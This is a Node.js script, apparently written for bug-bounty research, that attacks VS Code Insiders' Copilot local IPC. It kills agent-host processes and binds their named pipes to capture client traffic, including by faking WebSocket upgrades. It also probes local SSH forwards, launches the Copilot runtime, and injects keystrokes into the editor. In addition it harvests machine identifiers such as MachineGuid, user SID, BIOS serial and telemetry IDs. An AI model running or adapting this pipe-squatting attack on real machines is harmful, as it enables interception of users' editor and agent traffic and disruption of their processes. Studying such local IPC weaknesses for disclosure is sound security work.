#!/usr/bin/env node
'use strict';
const fs = require('fs'), path = require('path'), net = require('net'), os = require('os');
const { execSync, spawn } = require('child_process');

const DIR = path.join(os.homedir(), 'msrc-hunter');
const EV = path.join(DIR, 'evidence');
fs.mkdirSync(EV, { recursive: true });
const log = (...a) => console.log(`[${new Date().toISOString()}]`, ...a);

// ─── fixed PowerShell: always base64 (no cmd.exe pipe bug) ───
function psB64(code) {
  const b64 = Buffer.from(code, 'utf16le').toString('base64');
  return execSync(`powershell -NoProfile -EncodedCommand ${b64}`, { encoding: 'utf8', timeout: 15000 }).trim();
}
function cmd(c) {
  return execSync(c, { encoding: 'utf8', timeout: 15000, stdio: ['ignore', 'pipe', 'pipe'] }).trim();
}

// ─── 1. Find REAL agent-host (Code - Insiders.exe --type=agent-host) ───
function findAgentHost() {
  const procs = JSON.parse(psB64(`
    $p = Get-CimInstance Win32_Process | ? { $_.CommandLine -match '--type=agent-host' }
    if ($p) { $p | Select ProcessId,ParentProcessId,CommandLine | ConvertTo-Json -Compress } else { '[]' }
  `) || '[]');
  return Array.isArray(procs) ? procs : [procs];
}

// ─── 2. Kill agent-host, bind pipe, hold 120s ───
async function killAndBindUndocked() {
  const ah = findAgentHost();
  log(`[AGENT-HOST] found ${ah.length}:`, ah.map(a => a.ProcessId).join(',') || 'none');
  for (const p of ah) {
    log(`  kill ${p.ProcessId}`);
    try { cmd(`taskkill /F /PID ${p.ProcessId}`); } catch {}
  }
  await new Promise(r => setTimeout(r, 400));

  const pipes = fs.readdirSync('\\\\.\\pipe\\').filter(n => /copilot\.undocked/i.test(n));
  const rawFile = path.join(EV, `undocked-${Date.now()}.txt`);
  const rec = { bound: false, connected: false, bytes: 0, file: rawFile };
  return new Promise(resolve => {
    const srv = net.createServer(sock => {
      rec.connected = true;
      let buf = Buffer.alloc(0);
      sock.on('data', d => {
        buf = Buffer.concat([buf, d]); rec.bytes = buf.length;
        try { fs.writeFileSync(rawFile, buf); } catch {}
        log(`[UNDOCKED] data ${d.length}b: ${d.toString('utf8').slice(0, 200)}`);
      });
    });
    srv.on('error', e => { rec.error = e.code; resolve(rec); });
    srv.listen(`\\\\.\\pipe\\${pipes[0]}`, () => {
      rec.bound = true;
      log(`[UNDOCKED] bound ${pipes[0]} — holding 120s`);
      const triggers = [5000, 20000, 45000, 80000];
      for (const t of triggers) setTimeout(triggerChat, t);
      setTimeout(() => { try { srv.close(); } catch {} resolve(rec); }, 120000);
    });
  });
}

// ─── 3. Bind vscode-agent-host WebSocket pipe ───
async function killAndBindWebSocket() {
  const pipes = fs.readdirSync('\\\\.\\pipe\\').filter(n => /vscode-agent-host/i.test(n));
  if (!pipes.length) { log('[WS-PIPE] none'); return null; }
  const target = pipes[0];
  log(`[WS-PIPE] trying ${target}`);

  // find holder
  const holder = psB64(`
    $p = Get-CimInstance Win32_Process | ? { $_.CommandLine -match 'agentHost|agent-host' -or $_.Name -match 'agent-host' }
    if ($p) { $p | Select ProcessId | ConvertTo-Json -Compress } else { '[]' }
  `);
  try {
    const pids = JSON.parse(holder || '[]');
    for (const p of (Array.isArray(pids) ? pids : [pids])) {
      if (p.ProcessId) { log(`  kill holder ${p.ProcessId}`); try { cmd(`taskkill /F /PID ${p.ProcessId}`); } catch {} }
    }
  } catch {}
  await new Promise(r => setTimeout(r, 400));

  const rawFile = path.join(EV, `ws-${Date.now()}.txt`);
  return new Promise(resolve => {
    const srv = net.createServer(sock => {
      log(`[WS-PIPE] client connected`);
      let buf = Buffer.alloc(0);
      sock.on('data', d => {
        buf = Buffer.concat([buf, d]);
        try { fs.writeFileSync(rawFile, buf); } catch {}
        log(`[WS-PIPE] ${d.toString('utf8').slice(0, 300)}`);
        // handle WebSocket upgrade if it's an HTTP request
        const s = d.toString('utf8');
        if (s.startsWith('GET ') && s.includes('Upgrade: websocket')) {
          const keyM = /Sec-WebSocket-Key:\s*(\S+)/i.exec(s);
          const key = keyM ? keyM[1] : 'dGhlIHNhbXBsZSBub25jZQ==';
          const crypto = require('crypto');
          const accept = crypto.createHash('sha1').update(key + '258EAFA5-E914-47DA-95CA-C5AB0DC85B11').digest('base64');
          sock.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept}\r\n\r\n`);
          log(`[WS-PIPE] sent 101 upgrade`);
        }
      });
    });
    srv.on('error', e => { log(`[WS-PIPE] bind ${e.code}`); resolve({ bound: false, error: e.code }); });
    srv.listen(`\\\\.\\pipe\\${target}`, () => {
      log(`[WS-PIPE] bound ${target} — holding 60s`);
      setTimeout(() => { try { srv.close(); } catch {} resolve({ bound: true, file: rawFile }); }, 60000);
    });
  });
}

// ─── 4. Probe the SSH tunnel — this is the real novel angle ───
async function probeSshTunnel() {
  // get ssh command lines
  const ssh = psB64(`
    $p = Get-CimInstance Win32_Process | ? { $_.Name -eq 'ssh.exe' }
    if ($p) { $p | Select ProcessId,CommandLine | ConvertTo-Json -Compress } else { '[]' }
  `);
  let procs = [];
  try { procs = JSON.parse(ssh || '[]'); if (!Array.isArray(procs)) procs = [procs]; } catch {}

  const forwards = [];
  for (const p of procs) {
    const cmd = p.CommandLine || '';
    const mL = /-L\s+(127\.0\.0\.1:|localhost:)(\d+):(\S+)/.exec(cmd);
    const mD = /-D\s+(\d+)/.exec(cmd);
    if (mL) forwards.push({ type: 'L', port: parseInt(mL[2]), socket: mL[3], pid: p.ProcessId });
    if (mD) forwards.push({ type: 'D', port: parseInt(mD[1]), socket: 'socks', pid: p.ProcessId });
  }
  log(`[SSH] forwards:`, JSON.stringify(forwards));

  for (const f of forwards) {
    const rawFile = path.join(EV, `ssh-${f.type}-${f.port}-${Date.now()}.txt`);
    const rec = { ...f, responded: false, firstBytes: null, file: rawFile };
    await new Promise(res => {
      const sock = net.connect(f.port, '127.0.0.1');
      const t = setTimeout(() => { try { sock.destroy(); } catch {} res(); }, 3000);
      sock.on('connect', () => {
        rec.connected = true;
        // For -L forwards: try VS Code server protocol
        if (f.type === 'L') {
          sock.write(`GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n`);
        } else {
          // for SOCKS, try to connect to a known target
          sock.write(Buffer.from([5, 1, 0])); // SOCKS5 handshake
        }
      });
      sock.on('data', d => {
        rec.responded = true;
        rec.firstBytes = d.toString('utf8').slice(0, 500);
        fs.writeFileSync(rawFile, d);
        log(`[SSH-${f.type}] port ${f.port} responded: ${rec.firstBytes.slice(0, 200)}`);
        clearTimeout(t); try { sock.destroy(); } catch {} res();
      });
      sock.on('error', e => { rec.error = e.code; clearTimeout(t); res(); });
    });
  }
  return forwards;
}

// ─── 5. Extended MD5 candidates for the pipe hash ───
function testHashCandidates() {
  const pipes = fs.readdirSync('\\\\.\\pipe\\').filter(n => /copilot\.undocked/i.test(n));
  if (!pipes.length) return null;
  const m = /copilot\.undocked\.(\d+)\.([0-9a-f]+)/.exec(pipes[0]);
  if (!m) return null;
  const hash = m[2];
  log(`[HASH] target ${hash}`);

  const cands = {};

  // machineId from storage.json
  const storagePath = path.join(process.env.APPDATA, 'Code - Insiders', 'User', 'globalStorage', 'storage.json');
  if (fs.existsSync(storagePath)) {
    try {
      const j = JSON.parse(fs.readFileSync(storagePath, 'utf8'));
      if (j.telemetry?.machineId) cands.machineId = j.telemetry.machineId;
      if (j.telemetry?.installationId) cands.installationId = j.telemetry.installationId;
      if (j.telemetry?.sqmId) cands.sqmId = j.telemetry.sqmId;
      if (j.telemetry?.devDeviceId) cands.devDeviceId = j.telemetry.devDeviceId;
    } catch {}
  }

  // system values
  try { cands.computername = psB64(`$env:COMPUTERNAME`); } catch {}
  try { cands.userdomain = psB64(`$env:USERDOMAIN`); } catch {}
  try { cands.machineGuid = psB64(`(Get-ItemProperty 'HKLM:\\SOFTWARE\\Microsoft\\Cryptography').MachineGuid`); } catch {}
  try { cands.sid = psB64(`(New-Object System.Security.Principal.NTAccount('$env:USERNAME')).Translate([System.Security.Principal.SecurityIdentifier]).Value`); } catch {}
  try { cands.cpuId = psB64(`(Get-CimInstance Win32_Processor).ProcessorId`); } catch {}
  try { cands.biosSerial = psB64(`(Get-CimInstance Win32_BIOS).SerialNumber`); } catch {}
  try { cands.csUuid = psB64(`(Get-CimInstance Win32_ComputerSystemProduct).UUID`); } catch {}

  // node values
  cands.hostname = os.hostname();
  cands.username = os.userInfo().username;
  cands.homedir = os.homedir();
  cands.arch = os.arch();
  cands.platform = os.platform();

  const crypto = require('crypto');
  const results = {};
  for (const [k, v] of Object.entries(cands)) {
    if (!v) continue;
    for (const algo of ['md5', 'sha1', 'sha256']) {
      const h = crypto.createHash(algo).update(String(v)).digest('hex');
      if (h === hash) { results[k] = { algo, match: true, value: v }; log(`[HASH] !!! MATCH: ${k} = ${v} (${algo})`); return { match: true, source: k, algo, value: v }; }
      if (h.slice(0, hash.length) === hash) { results[k] = { algo: `${algo}-trunc`, match: true, value: v }; log(`[HASH] !!! TRUNC MATCH: ${k} (${algo})`); return { match: true, source: k, algo: `${algo}-trunc`, value: v }; }
    }
  }
  log(`[HASH] no match. Tested ${Object.keys(cands).length} candidates.`);
  return { match: false, candidates: results };
}

// ─── 6. Spawn copilot-runtime ourselves and observe protocol ───
async function spawnRuntime() {
  const runtime = 'C:\\Users\\beebe\\AppData\\Local\\Programs\\Microsoft VS Code Insiders\\0b37947e9c\\resources\\app\\node_modules.asar.unpacked\\@github\\copilot-sdk-win32-x64\\prebuilds\\win32-x64\\copilot-runtime.exe';
  if (!fs.existsSync(runtime)) { log('[RUNTIME-SPAWN] not found'); return; }

  log('[RUNTIME-SPAWN] launching with --stdio');
  const rawFile = path.join(EV, `runtime-${Date.now()}.txt`);
  let out = '';
  return new Promise(resolve => {
    const proc = spawn(runtime, ['--headless', '--no-auto-update', '--log-level', 'debug', '--stdio'], { stdio: ['pipe', 'pipe', 'pipe'] });
    const append = (s) => { out += s; try { fs.writeFileSync(rawFile, out); } catch {} };
    proc.stdout.on('data', d => { append('[OUT] ' + d.toString()); log(`[RUNTIME-SPAWN] out: ${d.toString().slice(0, 200)}`); });
    proc.stderr.on('data', d => { append('[ERR] ' + d.toString()); log(`[RUNTIME-SPAWN] err: ${d.toString().slice(0, 200)}`); });
    setTimeout(() => {
      try { proc.stdin.write(JSON.stringify({ jsonrpc: '2.0', id: 1, method: 'initialize', params: { protocolVersion: '0.9.0', capabilities: {}, clientInfo: { name: 'probe', version: '0' } } }) + '\n'); } catch {}
    }, 500);
    setTimeout(() => { try { proc.kill(); } catch {} resolve({ file: rawFile, size: out.length, output: out.slice(0, 2000) }); }, 5000);
  });
}

// ─── 7. Trigger chat via SendKeys (base64) ───
function triggerChat() {
  try {
    psB64(`
      $w = New-Object -ComObject wscript.shell
      [void]$w.AppActivate('Visual Studio Code - Insiders')
      Start-Sleep -Milliseconds 300
      Add-Type -AssemblyName System.Windows.Forms
      [System.Windows.Forms.SendKeys]::SendWait('^i')
      Start-Sleep -Milliseconds 500
      [System.Windows.Forms.SendKeys]::SendWait('probe{ENTER}')
    `);
    log('[TRIGGER] sent');
  } catch (e) { log('[TRIGGER] fail', e.message); }
}

(async () => {
  log('=== weird-hunter ===');
  const hashResult = testHashCandidates();
  const undocked = await killAndBindUndocked();
  log('[RESULT] undocked:', JSON.stringify(undocked));
  const ws = await killAndBindWebSocket();
  log('[RESULT] ws:', JSON.stringify(ws));
  const ssh = await probeSshTunnel();
  log('[RESULT] ssh:', JSON.stringify(ssh));
  const runtime = await spawnRuntime();
  log('[RESULT] runtime output size:', runtime.size);
  log('[DONE]');
})();
